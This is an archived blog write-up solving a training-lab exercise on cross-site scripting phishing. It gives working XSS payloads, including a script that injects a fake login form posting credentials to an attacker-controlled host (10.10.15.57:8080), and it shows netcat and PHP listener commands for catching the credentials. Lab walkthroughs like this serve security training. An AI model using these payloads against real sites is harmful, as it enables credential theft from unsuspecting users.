# Phishing — Cross-Site Scripting

- **Source URL:** https://medium.com/@mertbaykal/phishing-cross-site-scripting-4b62d6d7d730?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20260516231826/https://medium.com/@mertbaykal/phishing-cross-site-scripting-4b62d6d7d730
- **Fetched:** 2026-12-14
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/13734 (id 13734)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# Phishing — Cross-Site Scripting

Try to find a working XSS payload for the Image URL form found at ‘/phishing’ in the above server, and then use what you learned in this section to prepare a malicious URL that injects a malicious login form. Then visit ‘/phishing/send.php’ to send the URL to the victim, and they will log into the malicious login form. If you did everything correctly, you should receive the victim’s login credentials, which you can use to login to ‘/phishing/login.php’ and obtain the flag.

enter test

Let’s try using the payload \<img src=’\<img src=x onerror=alert(window.origin)>’> or you can try that ‘>\<script>alert(“xss”);\</script>


'><script>document.write('<h3>Please login to continue</h3><form action=http://OUR_IP:PORT/><input type="username" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');document.getElementById('urlform').remove();</script>
To prevent the > character from appearing on the screen and breaking the page layout, we add \<! — at the end of the payload. This turns the rest of the line into an HTML comment, so it doesn’t get rendered.

`'><script>document.write('<h3>Please login to continue</h3><form action=http://10.10.15.57:8080/><input type="username" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');document.getElementById('urlform').remove();</script><!--`
now test before phishing, start listining

`sudo nc -lvnp 8080`
yes it is working

Start php server:

```
mkdir /tmp/tmpserver
cd /tmp/tmpserver
vi index.php
sudo php -S 0.0.0.0:8080
```
before startig :

you can start now

`sudo php -S 0.0.0.0:8080`
go to /phishing/send.php and send

`'><script>document.write('<h3>Please login to continue</h3><form action=http://10.10.15.57:8080/><input type="username" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');document.getElementById('urlform').remove();</script><!--`
and username and password, now go to login page and login
